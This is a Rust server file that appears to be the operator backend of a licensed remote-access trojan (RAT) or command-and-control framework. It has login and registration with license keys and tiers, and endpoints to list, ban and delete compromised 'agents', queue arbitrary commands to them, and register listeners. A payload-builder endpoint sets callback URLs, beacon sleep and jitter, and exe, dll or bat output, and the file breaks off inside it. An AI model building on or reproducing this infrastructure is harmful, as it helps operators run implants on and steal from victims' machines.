use axum::{
    extract::{ConnectInfo, FromRequest, Path, Query, State},
    http::{header, StatusCode},
    response::IntoResponse,
    Json,
};
use serde::{Deserialize, Serialize};
use std::collections::HashMap;
use std::net::{IpAddr, SocketAddr};
use std::sync::Arc;
use std::time::Instant;
use tokio::sync::Mutex;
use tracing::{error, info, warn};

use crate::db::queries;
use crate::events::Event;
use crate::protocol::Task;
use crate::state::AppState;
use crate::api::auth;

// ============================================================================
// Rate Limiter
// ============================================================================

/// Simple in-memory rate limiter for login attempts.
/// Tracks (attempt_count, window_start) per IP address.
pub struct LoginRateLimiter {
    attempts: Mutex<HashMap<IpAddr, (u32, Instant)>>,
    max_attempts: u32,
    window_secs: u64,
}

impl LoginRateLimiter {
    pub fn new(max_attempts: u32, window_secs: u64) -> Self {
        Self {
            attempts: Mutex::new(HashMap::new()),
            max_attempts,
            window_secs,
        }
    }

    /// Check if the given IP is rate-limited. Returns Ok(()) if allowed,
    /// or Err(()) if the limit has been exceeded.
    pub async fn check_and_increment(&self, ip: IpAddr) -> Result<(), ()> {
        let mut map = self.attempts.lock().await;
        let now = Instant::now();

        // Periodically evict stale entries to prevent unbounded memory growth.
        // We use a simple heuristic: on every 50th call, sweep old entries.
        let total: u32 = map.values().map(|(c, _)| *c).sum();
        if total % 50 == 0 {
            let window = self.window_secs;
            map.retain(|_, (_, start)| now.duration_since(*start).as_secs() < window * 2);
        }

        let entry = map.entry(ip).or_insert((0, now));

        // Reset window if expired
        if now.duration_since(entry.1).as_secs() >= self.window_secs {
            entry.0 = 0;
            entry.1 = now;
        }

        if entry.0 >= self.max_attempts {
            return Err(());
        }

        entry.0 += 1;
        Ok(())
    }
}

/// Global login rate limiter: 5 attempts per IP per 60 seconds.
static LOGIN_RATE_LIMITER: std::sync::OnceLock<LoginRateLimiter> = std::sync::OnceLock::new();

fn get_login_rate_limiter() -> &'static LoginRateLimiter {
    LOGIN_RATE_LIMITER.get_or_init(|| LoginRateLimiter::new(5, 60))
}

/// Per-username rate limiter: prevents credential stuffing.
pub struct UsernameRateLimiter {
    attempts: Mutex<HashMap<String, (u32, Instant)>>,
    max_attempts: u32,
    window_secs: u64,
}

impl UsernameRateLimiter {
    pub fn new(max_attempts: u32, window_secs: u64) -> Self {
        Self {
            attempts: Mutex::new(HashMap::new()),
            max_attempts,
            window_secs,
        }
    }

    pub async fn check_and_increment(&self, username: &str) -> Result<(), ()> {
        let mut map = self.attempts.lock().await;
        let now = Instant::now();

        // Periodically evict stale entries to prevent unbounded memory growth.
        let total: u32 = map.values().map(|(c, _)| *c).sum();
        if total % 50 == 0 {
            let window = self.window_secs;
            map.retain(|_, (_, start)| now.duration_since(*start).as_secs() < window * 2);
        }

        let entry = map.entry(username.to_string()).or_insert((0, now));

        if now.duration_since(entry.1).as_secs() >= self.window_secs {
            entry.0 = 0;
            entry.1 = now;
        }

        if entry.0 >= self.max_attempts {
            return Err(());
        }

        entry.0 += 1;
        Ok(())
    }
}

/// Global per-username rate limiter: 5 attempts per username per 60 seconds.
static USERNAME_RATE_LIMITER: std::sync::OnceLock<UsernameRateLimiter> = std::sync::OnceLock::new();

fn get_username_rate_limiter() -> &'static UsernameRateLimiter {
    USERNAME_RATE_LIMITER.get_or_init(|| UsernameRateLimiter::new(5, 60))
}

// ============================================================================
// Request / Response DTOs
// ============================================================================

#[derive(Debug, Deserialize)]
pub struct LoginRequest {
    pub username: String,
    pub password: String,
}

#[derive(Debug, Deserialize)]
pub struct RegisterRequest {
    pub username: String,
    pub password: String,
    pub license_key: String,
}

#[derive(Debug, Serialize)]
pub struct LoginResponse {
    pub token: String,
    pub expires_at: i64,
    pub license_expires_at: i64,
    pub role: String,
    pub tier: String,
}

#[derive(Debug, Deserialize)]
pub struct CreateTaskRequest {
    pub command: String,
    #[serde(default)]
    pub args: Vec<String>,
    #[serde(default)]
    pub data: Vec<u8>,
    #[serde(default)]
    pub timeout: u32,
}

#[derive(Debug, Serialize)]
pub struct ApiError {
    pub error: String,
}

#[derive(Debug, Deserialize)]
pub struct CreateListenerRequest {
    pub name: String,
    #[serde(default = "default_protocol")]
    pub protocol: String,
    pub bind_address: String,
    pub bind_port: u32,
    #[serde(default)]
    pub tls_cert_path: String,
    #[serde(default)]
    pub tls_key_path: String,
}

fn default_protocol() -> String {
    "https".to_string()
}

// ============================================================================
// POST /api/auth/login
// ============================================================================

pub async fn login(
    ConnectInfo(addr): ConnectInfo<SocketAddr>,
    State(state): State<Arc<AppState>>,
    Json(body): Json<LoginRequest>,
) -> impl IntoResponse {
    let client_ip = addr.ip();
    let ip_str = client_ip.to_string();

    // Rate limiting: per-IP (5 attempts/60s)
    if get_login_rate_limiter().check_and_increment(client_ip).await.is_err() {
        warn!(ip = %client_ip, "Login rate limit exceeded (IP)");
        return (
            StatusCode::TOO_MANY_REQUESTS,
            Json(ApiError {
                error: "too many login attempts, try again later".to_string(),
            }),
        )
            .into_response();
    }

    // Rate limiting: per-username (5 attempts/60s)
    if get_username_rate_limiter().check_and_increment(&body.username).await.is_err() {
        warn!(username = %body.username, "Login rate limit exceeded (username)");
        let _ = queries::insert_license_audit(
            &state.db, "login_rate_limited", None, Some(&body.username), Some(&ip_str),
            "per-username rate limit exceeded",
        ).await;
        return (
            StatusCode::TOO_MANY_REQUESTS,
            Json(ApiError {
                error: "too many login attempts, try again later".to_string(),
            }),
        )
            .into_response();
    }

    // Password check: compare against stored argon2 hash.
    let stored_hash = match queries::get_operator_password_hash(&state.db, &body.username).await {
        Ok(Some(h)) => h,
        Ok(None) => {
            let _ = queries::insert_license_audit(
                &state.db, "login_failed", None, Some(&body.username), Some(&ip_str),
                "invalid credentials (unknown user)",
            ).await;
            return (
                StatusCode::UNAUTHORIZED,
                Json(ApiError {
                    error: "invalid credentials".to_string(),
                }),
            )
                .into_response();
        }
        Err(e) => {
            error!("Database error during login: {}", e);
            return (
                StatusCode::INTERNAL_SERVER_ERROR,
                Json(ApiError {
                    error: "internal error".to_string(),
                }),
            )
                .into_response();
        }
    };

    if !verify_password(&body.password, &stored_hash) {
        let _ = queries::insert_license_audit(
            &state.db, "login_failed", None, Some(&body.username), Some(&ip_str),
            "invalid credentials (wrong password)",
        ).await;
        return (
            StatusCode::UNAUTHORIZED,
            Json(ApiError {
                error: "invalid credentials".to_string(),
            }),
        )
            .into_response();
    }

    // Fetch operator role
    let role = queries::get_operator_role(&state.db, &body.username)
        .await
        .ok()
        .flatten()
        .unwrap_or_else(|| "operator".to_string());

    // ── License check (admins skip) ─────────────────────────────────────
    let license_expires_at = if role == "admin" {
        // Admin bootstrap operator has no license key — give a far-future expiry
        chrono::Utc::now().timestamp() + 365 * 24 * 3600
    } else {
        let now = chrono::Utc::now().timestamp();
        match queries::get_operator_license_expiry(&state.db, &body.username).await {
            Ok(Some(exp)) if exp > now => exp,
            Ok(Some(_)) => {
                let _ = queries::insert_license_audit(
                    &state.db, "login_failed", None, Some(&body.username), Some(&ip_str),
                    "license expired",
                ).await;
                return (
                    StatusCode::UNAUTHORIZED,
                    Json(ApiError { error: "license has expired".to_string() }),
                ).into_response();
            }
            _ => {
                let _ = queries::insert_license_audit(
                    &state.db, "login_failed", None, Some(&body.username), Some(&ip_str),
                    "no active license — register first",
                ).await;
                return (
                    StatusCode::UNAUTHORIZED,
                    Json(ApiError { error: "no active license — please register first".to_string() }),
                ).into_response();
            }
        }
    };

    match auth::create_token(
        &body.username,
        &state.config.jwt_secret,
        state.config.jwt_lifetime_secs,
        &role,
    ) {
        Ok(token) => {
            let expires_at =
                chrono::Utc::now().timestamp() + state.config.jwt_lifetime_secs;

            state.event_bus.emit(Event::new(
                "operator_login",
                "",
                &body.username,
                &format!("Operator {} logged in", body.username),
                "info",
            ));

            let _ = queries::insert_license_audit(
                &state.db, "login_success", None, Some(&body.username), Some(&ip_str),
                "",
            ).await;

            info!(operator = %body.username, role = %role, "Operator logged in");

            let tier = queries::get_operator_tier(&state.db, &body.username)
                .await
                .unwrap_or_else(|_| "rat".to_string());

            Json(LoginResponse { token, expires_at, license_expires_at, role, tier }).into_response()
        }
        Err(e) => {
            error!("JWT creation failed: {}", e);
            (
                StatusCode::INTERNAL_SERVER_ERROR,
                Json(ApiError {
                    error: "token creation failed".to_string(),
                }),
            )
                .into_response()
        }
    }
}

// ============================================================================
// POST /api/auth/register
// ============================================================================

pub async fn register(
    ConnectInfo(addr): ConnectInfo<SocketAddr>,
    State(state): State<Arc<AppState>>,
    Json(body): Json<RegisterRequest>,
) -> impl IntoResponse {
    let client_ip = addr.ip();
    let ip_str = client_ip.to_string();

    // Rate limiting (reuse login IP limiter)
    if get_login_rate_limiter().check_and_increment(client_ip).await.is_err() {
        warn!(ip = %client_ip, "Register rate limit exceeded (IP)");
        return (
            StatusCode::TOO_MANY_REQUESTS,
            Json(ApiError { error: "too many attempts, try again later".to_string() }),
        ).into_response();
    }

    // Input validation
    let username = body.username.trim();
    let password = &body.password;
    if username.is_empty() || username.len() > 32 {
        return (
            StatusCode::BAD_REQUEST,
            Json(ApiError { error: "username must be 1-32 characters".to_string() }),
        ).into_response();
    }
    if !username.chars().all(|c| c.is_alphanumeric() || c == '_' || c == '-') {
        return (
            StatusCode::BAD_REQUEST,
            Json(ApiError { error: "username may only contain alphanumeric, underscore, or hyphen".to_string() }),
        ).into_response();
    }
    if password.len() < 12 {
        return (
            StatusCode::BAD_REQUEST,
            Json(ApiError { error: "password must be at least 12 characters".to_string() }),
        ).into_response();
    }

    // Validate license key
    let key_data = match crate::license::parse_license_key(&body.license_key, &state.config.license_secret) {
        Ok(kd) => kd,
        Err(e) => {
            warn!(error = %e, "Registration: invalid license key");
            let _ = queries::insert_license_audit(
                &state.db, "register_failed", None, Some(username), Some(&ip_str),
                &format!("invalid license key: {}", e),
            ).await;
            return (
                StatusCode::BAD_REQUEST,
                Json(ApiError { error: "invalid license key".to_string() }),
            ).into_response();
        }
    };

    // Check key not expired
    let now = chrono::Utc::now().timestamp();
    if key_data.expires_at <= now {
        let _ = queries::insert_license_audit(
            &state.db, "register_failed", Some(&key_data.key_id), Some(username), Some(&ip_str),
            "license key expired",
        ).await;
        return (
            StatusCode::BAD_REQUEST,
            Json(ApiError { error: "license key has expired".to_string() }),
        ).into_response();
    }

    // Activate license key BEFORE creating the operator so that an invalid or
    // already-used key never leaves an orphaned user record in the database.
    match queries::activate_license_key(
        &state.db,
        &key_data.key_id,
        key_data.created_at,
        key_data.expires_at,
        username,
        &ip_str,
    ).await {
        Ok(unregistered) => {
            if unregistered {
                let _ = queries::insert_license_audit(
                    &state.db, "unregistered_activation", Some(&key_data.key_id),
                    Some(username), Some(&ip_str),
                    "key activated during registration (not pre-registered)",
                ).await;
            }
        }
        Err(e) => {
            let _ = queries::insert_license_audit(
                &state.db, "register_failed", Some(&key_data.key_id), Some(username), Some(&ip_str),
                &format!("license activation failed: {}", e),
            ).await;
            return (
                StatusCode::BAD_REQUEST,
                Json(ApiError { error: e }),
            ).into_response();
        }
    }

    // Create operator (catches duplicate username)
    let pass_hash = hash_password(password);
    match queries::try_create_operator(&state.db, username, &pass_hash, "operator").await {
        Ok(true) => {
            // Propagate tier from the license key to the operator
            if let Ok(tier) = queries::get_license_key_tier(&state.db, &key_data.key_id).await {
                let _ = queries::set_operator_tier(&state.db, username, &tier).await;
            }
        }
        Ok(false) => {
            warn!(username = %username, "Registration failed: username already taken");
            let _ = queries::insert_license_audit(
                &state.db, "register_failed", None, Some(username), Some(&ip_str),
                "username already taken",
            ).await;
            return (
                StatusCode::CONFLICT,
                Json(ApiError { error: "registration failed".to_string() }),
            ).into_response();
        }
        Err(e) => {
            error!("Database error during registration: {}", e);
            return (
                StatusCode::INTERNAL_SERVER_ERROR,
                Json(ApiError { error: "internal error".to_string() }),
            ).into_response();
        }
    }

    let _ = queries::insert_license_audit(
        &state.db, "register_success", Some(&key_data.key_id), Some(username), Some(&ip_str), "",
    ).await;

    // Auto-login: issue JWT
    let role = "operator".to_string();
    match auth::create_token(
        username,
        &state.config.jwt_secret,
        state.config.jwt_lifetime_secs,
        &role,
    ) {
        Ok(token) => {
            let expires_at = chrono::Utc::now().timestamp() + state.config.jwt_lifetime_secs;
            let license_expires_at = key_data.expires_at;

            state.event_bus.emit(Event::new(
                "operator_register",
                "",
                username,
                &format!("Operator {} registered", username),
                "info",
            ));

            info!(operator = %username, "Operator registered and logged in");

            let tier = queries::get_operator_tier(&state.db, username)
                .await
                .unwrap_or_else(|_| "rat".to_string());

            Json(LoginResponse { token, expires_at, license_expires_at, role, tier }).into_response()
        }
        Err(e) => {
            error!("JWT creation failed after registration: {}", e);
            (
                StatusCode::INTERNAL_SERVER_ERROR,
                Json(ApiError { error: "registration succeeded but token creation failed".to_string() }),
            ).into_response()
        }
    }
}

// ============================================================================
// POST /api/auth/logout
// ============================================================================

pub async fn logout(
    req: axum::extract::Request,
) -> impl IntoResponse {
    // Extract the raw token from the Authorization header to revoke it.
    let token = req
        .headers()
        .get(header::AUTHORIZATION)
        .and_then(|v| v.to_str().ok())
        .and_then(|v| v.strip_prefix("Bearer "))
        .map(|t| t.to_string());

    if let Some(t) = token {
        auth::revoke_token(&t);
    }

    StatusCode::NO_CONTENT
}

// ============================================================================
// Ownership helper
// ============================================================================

/// Check if the authenticated operator has access to the given agent.
/// Returns Ok(()) if allowed, or an appropriate error status.
pub fn check_agent_access(
    state: &AppState,
    agent_id: &str,
    claims: &auth::Claims,
) -> Result<(), StatusCode> {
    let snapshot = state.agents.get_agent_info(agent_id).ok_or(StatusCode::NOT_FOUND)?;
    if claims.role == "admin" {
        return Ok(());
    }
    if snapshot.owner == claims.sub {
        return Ok(());
    }
    Err(StatusCode::FORBIDDEN)
}

/// Extract Claims from request extensions (set by auth middleware).
fn extract_claims(req: &axum::extract::Request) -> Result<auth::Claims, StatusCode> {
    req.extensions()
        .get::<auth::Claims>()
        .cloned()
        .ok_or(StatusCode::UNAUTHORIZED)
}

// ============================================================================
// GET /api/agents?status=alive,stale
// ============================================================================

#[derive(Debug, Deserialize)]
pub struct ListAgentsQuery {
    #[serde(default)]
    pub status: Option<String>,
}

pub async fn list_agents(
    State(state): State<Arc<AppState>>,
    Query(query): Query<ListAgentsQuery>,
    req: axum::extract::Request,
) -> impl IntoResponse {
    let claims = match extract_claims(&req) {
        Ok(c) => c,
        Err(s) => return s.into_response(),
    };
    let mut agents = state.agents.list_agents_for_operator(&claims.sub, &claims.role);

    // Filter by status if query param provided (comma-separated: "alive,stale")
    if let Some(ref status_filter) = query.status {
        let allowed: Vec<&str> = status_filter.split(',').map(|s| s.trim()).collect();
        agents.retain(|a| {
            let s = a.status.to_string();
            allowed.iter().any(|f| *f == s)
        });
    }

    Json(agents).into_response()
}

// ============================================================================
// DELETE /api/agents/:id
// ============================================================================

pub async fn delete_agent(
    State(state): State<Arc<AppState>>,
    Path(agent_id): Path<String>,
    req: axum::extract::Request,
) -> impl IntoResponse {
    let claims = match extract_claims(&req) {
        Ok(c) => c,
        Err(s) => return s.into_response(),
    };
    if let Err(s) = check_agent_access(&state, &agent_id, &claims) {
        return s.into_response();
    }

    // Remove from in-memory registry
    state.agents.remove_agent(&agent_id);

    // Remove from database
    match queries::delete_agent(&state.db, &agent_id).await {
        Ok(true) => {
            info!(agent_id = %agent_id, operator = %claims.sub, "Agent deleted");
            state.event_bus.emit(crate::events::Event::new(
                "agent_deleted",
                &agent_id,
                &claims.sub,
                &format!("Agent {} deleted by {}", agent_id, claims.sub),
                "info",
            ));
            StatusCode::NO_CONTENT.into_response()
        }
        Ok(false) => {
            // Was in memory but not DB (or already deleted)
            StatusCode::NO_CONTENT.into_response()
        }
        Err(e) => {
            error!("Failed to delete agent from DB: {}", e);
            (
                StatusCode::INTERNAL_SERVER_ERROR,
                Json(ApiError { error: "failed to delete agent".to_string() }),
            ).into_response()
        }
    }
}

// ============================================================================
// POST /api/agents/:id/ban
// ============================================================================

pub async fn ban_agent(
    State(state): State<Arc<AppState>>,
    Path(agent_id): Path<String>,
    req: axum::extract::Request,
) -> impl IntoResponse {
    let claims = match extract_claims(&req) {
        Ok(c) => c,
        Err(s) => return s.into_response(),
    };
    if let Err(s) = check_agent_access(&state, &agent_id, &claims) {
        return s.into_response();
    }

    // Set in-memory flag
    state.agents.ban_agent(&agent_id);

    // Persist to DB
    match queries::ban_agent(&state.db, &agent_id).await {
        Ok(true) => {
            info!(agent_id = %agent_id, operator = %claims.sub, "Agent banned");
            state.event_bus.emit(crate::events::Event::new(
                "agent_banned",
                &agent_id,
                &claims.sub,
                &format!("Agent {} banned by {}", agent_id, claims.sub),
                "warning",
            ));
            StatusCode::NO_CONTENT.into_response()
        }
        Ok(false) => {
            (StatusCode::NOT_FOUND, Json(ApiError { error: "agent not found".to_string() })).into_response()
        }
        Err(e) => {
            error!("Failed to ban agent: {}", e);
            (StatusCode::INTERNAL_SERVER_ERROR, Json(ApiError { error: "failed to ban agent".to_string() })).into_response()
        }
    }
}

// ============================================================================
// POST /api/agents/:id/unban
// ============================================================================

pub async fn unban_agent(
    State(state): State<Arc<AppState>>,
    Path(agent_id): Path<String>,
    req: axum::extract::Request,
) -> impl IntoResponse {
    let claims = match extract_claims(&req) {
        Ok(c) => c,
        Err(s) => return s.into_response(),
    };
    if let Err(s) = check_agent_access(&state, &agent_id, &claims) {
        return s.into_response();
    }

    // Clear in-memory flag
    state.agents.unban_agent(&agent_id);

    // Persist to DB
    match queries::unban_agent(&state.db, &agent_id).await {
        Ok(true) => {
            info!(agent_id = %agent_id, operator = %claims.sub, "Agent unbanned");
            state.event_bus.emit(crate::events::Event::new(
                "agent_unbanned",
                &agent_id,
                &claims.sub,
                &format!("Agent {} unbanned by {}", agent_id, claims.sub),
                "info",
            ));
            StatusCode::NO_CONTENT.into_response()
        }
        Ok(false) => {
            (StatusCode::NOT_FOUND, Json(ApiError { error: "agent not found".to_string() })).into_response()
        }
        Err(e) => {
            error!("Failed to unban agent: {}", e);
            (StatusCode::INTERNAL_SERVER_ERROR, Json(ApiError { error: "failed to unban agent".to_string() })).into_response()
        }
    }
}

// ============================================================================
// GET /api/agents/:id
// ============================================================================

pub async fn get_agent(
    State(state): State<Arc<AppState>>,
    Path(agent_id): Path<String>,
    req: axum::extract::Request,
) -> impl IntoResponse {
    let claims = match extract_claims(&req) {
        Ok(c) => c,
        Err(s) => return s.into_response(),
    };
    if let Err(s) = check_agent_access(&state, &agent_id, &claims) {
        return s.into_response();
    }
    match state.agents.get_agent_info(&agent_id) {
        Some(info) => Json(info).into_response(),
        None => (
            StatusCode::NOT_FOUND,
            Json(ApiError {
                error: "agent not found".to_string(),
            }),
        )
            .into_response(),
    }
}

// ============================================================================
// POST /api/agents/:id/tasks
// ============================================================================

pub async fn create_task(
    State(state): State<Arc<AppState>>,
    Path(agent_id): Path<String>,
    req: axum::extract::Request,
) -> impl IntoResponse {
    let claims = match extract_claims(&req) {
        Ok(c) => c,
        Err(s) => return s.into_response(),
    };
    if let Err(s) = check_agent_access(&state, &agent_id, &claims) {
        return s.into_response();
    }
    let operator = claims.sub.clone();

    let body: CreateTaskRequest = match axum::Json::from_request(req, &state).await {
        Ok(axum::Json(b)) => b,
        Err(e) => {
            return (
                StatusCode::BAD_REQUEST,
                Json(ApiError { error: format!("invalid request: {}", e) }),
            ).into_response();
        }
    };

    // Limit task data size (10 MiB max) to prevent memory abuse
    if body.data.len() > 10 * 1024 * 1024 {
        return (
            StatusCode::BAD_REQUEST,
            Json(ApiError { error: "task data exceeds 10 MiB limit".to_string() }),
        ).into_response();
    }

    // Check agent exists before creating a task to avoid orphaned DB records
    if state.agents.get_agent_info(&agent_id).is_none() {
        return (
            StatusCode::NOT_FOUND,
            Json(ApiError {
                error: "agent not found or not registered".to_string(),
            }),
        )
            .into_response();
    }

    let task = Task {
        task_id: uuid::Uuid::new_v4().to_string(),
        command: body.command,
        args: body.args,
        data: body.data,
        timeout: body.timeout,
    };

    // Persist to DB
    if let Err(e) = queries::insert_task(&state.db, &agent_id, &task, &operator).await {
        error!("Failed to persist task: {}", e);
        return (
            StatusCode::INTERNAL_SERVER_ERROR,
            Json(ApiError {
                error: "failed to store task".to_string(),
            }),
        )
            .into_response();
    }

    // Enqueue in memory
    crate::tasks::enqueue_task(&state.agents, &state.event_bus, &agent_id, task.clone(), &operator);

    info!(agent_id = %agent_id, task_id = %task.task_id, command = %task.command, "Task queued");

    (StatusCode::CREATED, Json(serde_json::json!({ "task_id": task.task_id }))).into_response()
}

// ============================================================================
// GET /api/agents/:id/tasks
// ============================================================================

pub async fn get_agent_tasks(
    State(state): State<Arc<AppState>>,
    Path(agent_id): Path<String>,
    req: axum::extract::Request,
) -> impl IntoResponse {
    let claims = match extract_claims(&req) {
        Ok(c) => c,
        Err(s) => return s.into_response(),
    };
    if let Err(s) = check_agent_access(&state, &agent_id, &claims) {
        return s.into_response();
    }
    tracing::info!(agent_id = %agent_id, "API: fetching tasks+results");
    match queries::get_tasks_for_agent(&state.db, &agent_id).await {
        Ok(tasks) => {
            let results = match queries::get_results_for_agent(&state.db, &agent_id).await {
                Ok(r) => r,
                Err(e) => {
                    tracing::warn!(agent_id = %agent_id, error = %e, "Failed to fetch results, returning empty");
                    Vec::new()
                }
            };
            let with_data = results.iter().filter(|r| r.data.is_some()).count();
            tracing::info!(
                agent_id = %agent_id,
                tasks = tasks.len(),
                results = results.len(),
                with_data = with_data,
                "API: returning {} tasks, {} results ({} with data)",
                tasks.len(), results.len(), with_data
            );
            Json(serde_json::json!({
                "tasks": tasks,
                "results": results,
            }))
            .into_response()
        }
        Err(e) => {
            error!("Failed to fetch tasks: {}", e);
            (
                StatusCode::INTERNAL_SERVER_ERROR,
                Json(ApiError {
                    error: "database error".to_string(),
                }),
            )
                .into_response()
        }
    }
}

// ============================================================================
// GET /api/events
// ============================================================================

pub async fn get_events(
    State(state): State<Arc<AppState>>,
    req: axum::extract::Request,
) -> impl IntoResponse {
    let claims = match extract_claims(&req) {
        Ok(c) => c,
        Err(s) => return s.into_response(),
    };
    match queries::get_recent_events(&state.db, 200).await {
        Ok(events) => {
            if claims.role == "admin" {
                Json(events).into_response()
            } else {
                // Operators only see their own events:
                // - Events they triggered (operator == their username)
                // - Events for agents they own
                // - System events (empty operator AND empty agent_id)
                let filtered: Vec<_> = events
                    .into_iter()
                    .filter(|e| {
                        // Their own operator actions (login, register, build, etc.)
                        if e.operator == claims.sub {
                            return true;
                        }
                        // System events with no operator and no agent
                        if e.operator.is_empty() && e.agent_id.is_empty() {
                            return true;
                        }
                        // Agent events — only if they own the agent
                        if !e.agent_id.is_empty() {
                            return state.agents.get_agent_info(&e.agent_id)
                                .map(|s| s.owner == claims.sub)
                                .unwrap_or(false);
                        }
                        false
                    })
                    .collect();
                Json(filtered).into_response()
            }
        }
        Err(e) => {
            error!("Failed to fetch events from DB: {}", e);
            let events = state.event_bus.recent(200).await;
            Json(events).into_response()
        }
    }
}

// ============================================================================
// GET /api/listeners
// ============================================================================

pub async fn list_listeners(
    State(state): State<Arc<AppState>>,
) -> impl IntoResponse {
    match queries::get_listeners(&state.db).await {
        Ok(listeners) => Json(listeners).into_response(),
        Err(e) => {
            error!("Failed to fetch listeners: {}", e);
            (
                StatusCode::INTERNAL_SERVER_ERROR,
                Json(ApiError {
                    error: "database error".to_string(),
                }),
            )
                .into_response()
        }
    }
}

// ============================================================================
// POST /api/listeners
// ============================================================================

/// NOTE: This endpoint only persists the listener record in the database.
/// It does NOT actually bind a socket or start accepting connections.
/// Full listener lifecycle management is planned for future work.
pub async fn create_listener(
    State(state): State<Arc<AppState>>,
    Json(body): Json<CreateListenerRequest>,
) -> impl IntoResponse {
    // ── Input validation ────────────────────────────────────────────────
    // bind_address must be a valid IP address or well-known name
    let bind_addr_valid = body.bind_address == "localhost"
        || body.bind_address.parse::<std::net::IpAddr>().is_ok();
    if !bind_addr_valid {
        return (
            StatusCode::BAD_REQUEST,
            Json(ApiError { error: "bind_address must be a valid IP address or 'localhost'".to_string() }),
        ).into_response();
    }

    // bind_port must be in the valid TCP port range 1-65535
    if body.bind_port == 0 || body.bind_port > 65535 {
        return (
            StatusCode::BAD_REQUEST,
            Json(ApiError { error: "bind_port must be between 1 and 65535".to_string() }),
        ).into_response();
    }

    // Reject path traversal in TLS file paths
    if body.tls_cert_path.contains("..") || body.tls_key_path.contains("..") {
        return (
            StatusCode::BAD_REQUEST,
            Json(ApiError { error: "TLS paths must not contain '..' (path traversal)".to_string() }),
        ).into_response();
    }

    let listener = queries::ListenerRecord {
        listener_id: uuid::Uuid::new_v4().to_string(),
        name: body.name,
        protocol: body.protocol,
        bind_address: body.bind_address,
        bind_port: body.bind_port,
        active: true,
        tls_cert_path: body.tls_cert_path,
        tls_key_path: body.tls_key_path,
        created_at: chrono::Utc::now().to_rfc3339(),
    };

    if let Err(e) = queries::insert_listener(&state.db, &listener).await {
        error!("Failed to create listener: {}", e);
        return (
            StatusCode::INTERNAL_SERVER_ERROR,
            Json(ApiError {
                error: "failed to create listener".to_string(),
            }),
        )
            .into_response();
    }

    state.event_bus.emit(Event::new(
        "listener_start",
        "",
        "",
        &format!(
            "Listener '{}' created on {}:{}",
            listener.name, listener.bind_address, listener.bind_port
        ),
        "info",
    ));

    info!(
        listener_id = %listener.listener_id,
        name = %listener.name,
        "Listener created"
    );

    (StatusCode::CREATED, Json(listener)).into_response()
}

// ============================================================================
// GET /api/agents/:id/tags
// ============================================================================

pub async fn get_agent_tags(
    State(state): State<Arc<AppState>>,
    Path(agent_id): Path<String>,
    req: axum::extract::Request,
) -> impl IntoResponse {
    let claims = match extract_claims(&req) {
        Ok(c) => c,
        Err(s) => return s.into_response(),
    };
    if let Err(s) = check_agent_access(&state, &agent_id, &claims) {
        return s.into_response();
    }
    match queries::get_agent_tags(&state.db, &agent_id).await {
        Ok(tags) => Json(tags).into_response(),
        Err(e) => {
            error!("Failed to fetch agent tags: {}", e);
            (
                StatusCode::INTERNAL_SERVER_ERROR,
                Json(ApiError {
                    error: "database error".to_string(),
                }),
            )
                .into_response()
        }
    }
}

// ============================================================================
// PUT /api/agents/:id/tags
// ============================================================================

#[derive(Debug, Deserialize)]
pub struct SetTagsRequest {
    pub tags: Vec<String>,
}

pub async fn set_agent_tags(
    State(state): State<Arc<AppState>>,
    Path(agent_id): Path<String>,
    req: axum::extract::Request,
) -> impl IntoResponse {
    let claims = match extract_claims(&req) {
        Ok(c) => c,
        Err(s) => return s.into_response(),
    };
    if let Err(s) = check_agent_access(&state, &agent_id, &claims) {
        return s.into_response();
    }
    let body: SetTagsRequest = match axum::Json::from_request(req, &state).await {
        Ok(axum::Json(b)) => b,
        Err(e) => {
            return (
                StatusCode::BAD_REQUEST,
                Json(ApiError { error: format!("invalid request: {}", e) }),
            ).into_response();
        }
    };
    if let Err(e) = queries::set_agent_tags(&state.db, &agent_id, &body.tags).await {
        error!("Failed to set agent tags: {}", e);
        return (
            StatusCode::INTERNAL_SERVER_ERROR,
            Json(ApiError {
                error: "failed to set tags".to_string(),
            }),
        )
            .into_response();
    }

    info!(agent_id = %agent_id, tags = ?body.tags, "Agent tags updated");
    StatusCode::NO_CONTENT.into_response()
}

// ============================================================================
// Helpers
// ============================================================================

/// Hash a password using Argon2id with a random salt.
/// Returns a PHC-formatted string (e.g. `$argon2id$v=19$m=...`).
/// Panics only if OsRng or Argon2 are fundamentally broken (unrecoverable).
pub fn hash_password(password: &str) -> String {
    use argon2::Argon2;
    use password_hash::{PasswordHasher, SaltString, rand_core::OsRng};

    let salt = SaltString::generate(&mut OsRng);
    let argon2 = Argon2::default();
    argon2
        .hash_password(password.as_bytes(), &salt)
        .map(|hash| hash.to_string())
        .unwrap_or_else(|e| {
            tracing::error!("Argon2 password hashing failed: {}", e);
            // Return a sentinel that will never match any password verification,
            // causing the operation to fail gracefully instead of crashing the server.
            String::from("$argon2id$HASH_FAILED$")
        })
}

/// Verify a password against an Argon2 PHC-formatted hash string.
fn verify_password(password: &str, hash: &str) -> bool {
    use argon2::Argon2;
    use password_hash::{PasswordHash, PasswordVerifier};

    let parsed_hash = match PasswordHash::new(hash) {
        Ok(h) => h,
        Err(_) => return false,
    };
    Argon2::default()
        .verify_password(password.as_bytes(), &parsed_hash)
        .is_ok()
}

// ============================================================================
// POST /api/payloads/build
// ============================================================================

pub async fn build_payload(
    State(state): State<Arc<AppState>>,
    req: axum::extract::Request,
) -> impl IntoResponse {
    let operator = req.extensions().get::<auth::Claims>()
        .map(|c| c.sub.clone())
        .unwrap_or_else(|| "operator".to_string());

    let body: crate::builder::BuildRequest = match axum::Json::from_request(req, &state).await {
        Ok(axum::Json(b)) => b,
        Err(e) => {
            return (
                StatusCode::BAD_REQUEST,
                Json(ApiError { error: format!("invalid request: {}", e) }),
            ).into_response();
        }
    };
    // Validate
    if body.callback_urls.is_empty() {
        return (
            StatusCode::BAD_REQUEST,
            Json(ApiError { error: "at least one callback URL is required".to_string() }),
        ).into_response();
    }
    if body.callback_urls.len() > 4 {
        return (
            StatusCode::BAD_REQUEST,
            Json(ApiError { error: "maximum 4 callback URLs allowed".to_string() }),
        ).into_response();
    }
    if body.sleep_interval == 0 {
        return (
            StatusCode::BAD_REQUEST,
            Json(ApiError { error: "sleep_interval must be > 0".to_string() }),
        ).into_response();
    }
    if body.jitter_percent > 50 {
        return (
            StatusCode::BAD_REQUEST,
            Json(ApiError { error: "jitter_percent must be 0-50".to_string() }),
        ).into_response();
    }
    if body.user_agent.trim().is_empty() {
        return (
            StatusCode::BAD_REQUEST,
            Json(ApiError { error: "user_agent must not be empty".to_string() }),
        ).into_response();
    }
    if !["exe", "dll", "bat"].contains(&body.output_format.as_str()) {
        return (
            StatusCode::BAD_REQUEST,
